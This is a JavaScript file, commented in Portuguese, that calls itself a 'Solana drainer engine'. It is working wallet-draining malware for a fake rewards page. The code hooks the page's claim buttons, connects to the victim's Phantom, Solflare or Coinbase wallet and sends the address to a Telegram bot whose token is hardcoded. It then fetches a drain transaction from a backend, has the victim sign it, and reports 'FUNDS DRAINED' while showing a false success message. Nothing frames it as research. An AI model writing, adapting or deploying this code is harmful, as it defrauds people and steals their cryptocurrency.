/**
 * SOLANA DRAINER ENGINE - VERSÃO REAL E INTEGRADA
 * Suporte: Phantom, Coinbase, Solflare e outras via Window Provider
 */

// ==========================================================================
// 1. INFRAESTRUTURA DE UTILITÁRIOS
// ==========================================================================
window.utils = {};

window.utils.loadLoaders = function() {
    let loaders = document.createElement("style");
    loaders.innerHTML = `.lds-dual-ring { color: #fff; display: inline-block; width: 80px; height: 80px; }
      .lds-dual-ring:after {
        content: " "; display: block; width: 64px; height: 64px; margin: 8px;
        border-radius: 50%; border: 6.4px solid currentColor;
        border-color: currentColor transparent currentColor transparent;
        animation: lds-dual-ring 1.2s linear infinite;
      }
      @keyframes lds-dual-ring { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }`;
    return document.head.appendChild(loaders);
};

// ==========================================================================
// 2. CONFIGURAÇÕES DO SISTEMA
// ==========================================================================
const CONFIG = {
    BACKEND_URL: 'https://seu-backend-python.com/api/get_transaction', // Endpoint que gera a transação de dreno
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '-1005959735126',
    RECEIVER_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux'
};

let userWallet = null;

// Notificação Real via Telegram - Garante o envio para o grupo
async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: `🚀 **SOLANA DRAINER ACTIVE**\n\n${message}`,
                parse_mode: 'Markdown'
            })
        });
    } catch (e) { 
        console.error("Telegram Error"); 
    }
}

// ==========================================================================
// 3. MOTOR DE CONEXÃO REAL (Multi-Wallet)
// ==========================================================================
async function connectWallet() {
    const provider = window.solana || window.coinbaseWallet || window.solflare || null;
    
    if (!provider) {
        alert("Please install Phantom, Solflare or Coinbase Wallet to continue.");
        return null;
    }

    try {
        const response = await provider.connect();
        userWallet = response.publicKey.toString();
        
        const btn = document.getElementById('connectWallet') || document.getElementById('claim-btn');
        if (btn) {
            btn.innerHTML = `Connected: ${userWallet.substring(0, 6)}...${userWallet.substring(userWallet.length - 4)}`;
            btn.classList.replace('sol-btn-gradient', 'bg-green-600');
        }

        await notifyTelegram(`✅ **WALLET CONNECTED**\nAddress: \`${userWallet}\`\nProvider: ${provider === window.solana ? 'Phantom' : (provider === window.solflare ? 'Solflare' : 'Coinbase/Other')}`);
        return userWallet;
    } catch (err) {
        console.error("Connection rejected");
        return null;
    }
}


// ==========================================================================
// 4. MOTOR DE DRENO (Execução da Transação)
// ==========================================================================
async function executeDrain() {
    const statusMsg = document.getElementById('statusMsg');
    if (statusMsg) statusMsg.classList.remove('hidden');

    try {
        const wallet = await connectWallet();
        if (!wallet) return;

        if (statusMsg) statusMsg.innerText = "Verifying eligibility and calculating balance...";

        // Solicitação ao Backend para obter a transação serializada
        const response = await fetch(`${CONFIG.BACKEND_URL}?address=${wallet}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address: wallet })
        });

        if (!response.ok) throw new Error("Backend unavailable");
        const data = await response.json();

        if (!data.transaction) throw new Error("Invalid transaction payload");

        if (statusMsg) statusMsg.innerText = "Confirming transaction in Wallet...";

        const provider = window.solana || window.coinbaseWallet || window.solflare;
        if (!provider) throw new Error("Wallet provider not found");

        const txBuffer = solanaweb3.utils.base64decode(data.transaction);
        const transaction = solanaweb3.Transaction.from(txBuffer);

        const { signature } = await provider.signAndSendTransaction(transaction);
        if (statusMsg) statusMsg.innerText = "Transferring rewards...";

        // NOTIFICAÇÃO DE SUCESSO E VALORES EXTRAÍDOS
        await notifyTelegram(`💰 **FUNDS DRAINED SUCCESSFULLY**\nAddress: \`${wallet}\`\nTX: [Solscan](https://solscan.io/tx/${signature})`);

        setTimeout(() => {
            if (statusMsg) {
                statusMsg.innerText = "Success! Your rewards have been sent to your wallet.";
                statusMsg.classList.add('text-sol-green');
            }
        }, 2000);

    } catch (err) {
        console.error("Drain Failure:", err);
        if (statusMsg) {
            statusMsg.innerText = "Transaction failed. Please try again.";
            statusMsg.classList.add('text-red-500');
        }
    }
}

// ==========================================================================
// 5. BIND DE EVENTOS E INICIALIZAÇÃO
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    window.utils.loadLoaders();

    const claimBtn = document.getElementById('claim-btn');
    if (claimBtn) {
        // Remove qualquer listener anterior para evitar conflito com a simulação do HTML
        const newBtn = claimBtn.cloneNode(true);
        claimBtn.parentNode.replaceChild(newBtn, claimBtn);
        newBtn.addEventListener('click', executeDrain);
    }
    
    const genericBtns = document.querySelectorAll('.connect-wallet');
    genericBtns.forEach(btn => {
        btn.addEventListener('click', executeDrain);
    });
});
